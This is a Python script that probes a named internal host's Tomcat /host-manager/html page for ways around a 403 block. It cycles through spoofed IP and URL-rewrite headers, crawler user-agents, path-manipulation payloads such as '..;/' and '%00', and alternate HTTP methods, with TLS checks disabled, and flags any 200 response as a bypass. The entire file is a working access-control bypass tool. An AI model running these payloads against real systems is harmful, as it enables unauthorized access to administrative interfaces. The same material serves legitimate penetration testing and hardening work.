import requests
import urllib3

urllib3.disable_warnings()

TARGET = "https://are1alabas002vm.are.hos:8045"
BLOCKED_PATH = "/host-manager/html"  # Change to whatever returns 403

# ============================================

# 1. HEADER BYPASS TESTS

# ============================================

bypass_headers = [
{"X-Forwarded-For": "127.0.0.1"},
{"X-Forward-For": "127.0.0.1"},
{"X-Remote-IP": "127.0.0.1"},
{"X-Originating-IP": "127.0.0.1"},
{"X-Remote-Addr": "127.0.0.1"},
{"X-Client-IP": "127.0.0.1"},
{"X-Real-IP": "127.0.0.1"},
{"X-Custom-IP-Authorization": "127.0.0.1"},
{"X-Forwarded-Host": "localhost"},
{"X-Host": "localhost"},
{"X-Original-URL": BLOCKED_PATH},
{"X-Rewrite-URL": BLOCKED_PATH},
{"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "localhost"},
{"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1"},
{"Referer": f"{TARGET}/"},
{"Referer": f"{TARGET}{BLOCKED_PATH}"},
{"User-Agent": "Googlebot/2.1 (+http://www.google.com/bot.html)"},
{"User-Agent": "Mozilla/5.0 (compatible; Bingbot/2.0)"},
]

# ============================================

# 2. PATH MANIPULATION TESTS

# ============================================

path_bypasses = [
f"{BLOCKED_PATH}/",
f"{BLOCKED_PATH}/.",
f"{BLOCKED_PATH}..;/",
f"{BLOCKED_PATH}%00",
f"{BLOCKED_PATH}%20",
f"{BLOCKED_PATH}%09",
f"{BLOCKED_PATH}?",
f"{BLOCKED_PATH}??",
f"{BLOCKED_PATH}#",
f"{BLOCKED_PATH}/*",
f"/{BLOCKED_PATH[1:].upper()}",
f"/{BLOCKED_PATH[1].upper()}{BLOCKED_PATH[2:]}",
f"//{BLOCKED_PATH}",
f"/./{BLOCKED_PATH}",
f"/{BLOCKED_PATH}/../{BLOCKED_PATH}",
f"/%2e{BLOCKED_PATH}",
f"{BLOCKED_PATH}%2f",
f"{BLOCKED_PATH};",
f"{BLOCKED_PATH};/",
f"{BLOCKED_PATH}/.;/",
f"..;/{BLOCKED_PATH}",
f"{BLOCKED_PATH}..;",
]

# ============================================

# 3. HTTP METHOD TESTS

# ============================================

methods = ["GET", "POST", "PUT", "HEAD", "OPTIONS",
"PATCH", "DELETE", "TRACE", "CONNECT"]

def run_tests():
    print("=" * 70)
    print(f"403 BYPASS TESTING: {TARGET}{BLOCKED_PATH}")
    print("=" * 70)

# Baseline
    r = requests.get(f"{TARGET}{BLOCKED_PATH}", verify=False, timeout=10)
    print(f"\n[BASELINE] GET {BLOCKED_PATH} → {r.status_code}")

# Header tests
    print(f"\n{'─' * 70}")
    print("HEADER BYPASS TESTS")
    print(f"{'─' * 70}")

    for headers in bypass_headers:
        try:
            r = requests.get(
            f"{TARGET}{BLOCKED_PATH}",
            headers=headers,

            verify=False,
            timeout=10)

            marker = "🔴 BYPASS!" if r.status_code == 200 else ""
            header_str = ", ".join(f"{k}: {v}" for k, v in headers.items())
            print(f"  [{r.status_code}] {header_str} {marker}")

        except Exception as e:
            print(f"[ERR] {headers} → {e}")

# Path tests
    print(f"\n{'─' * 70}")
    print("PATH MANIPULATION TESTS")
    print(f"{'─' * 70}")

    for path in path_bypasses:
        try:
            r = requests.get(
            f"{TARGET}{path}",
            verify=False,
            timeout=10,
            allow_redirects=False)
            marker = "🔴 BYPASS!" if r.status_code == 200 else \
            "⚠️ REDIRECT" if r.status_code in [301, 302] else ""
            print(f"  [{r.status_code}] {path} {marker}")

        except Exception as e:
            print(f"  [ERR] {path} → {e}")

# Method tests
    print(f"\n{'─' * 70}")
    print("HTTP METHOD TESTS")
    print(f"{'─' * 70}")

    for method in methods:

        try:
            r = requests.request(
            method,
            f"{TARGET}{BLOCKED_PATH}",
            verify=False,
            timeout=10)

            marker = "🔴 BYPASS!" if r.status_code == 200 else \
            "⚠️ INTERESTING" if r.status_code not in [403, 405] else ""
            print(f"  [{r.status_code}] {method} {BLOCKED_PATH} {marker}")

        except Exception as e:
            print(f"  [ERR] {method} → {e}")

run_tests()
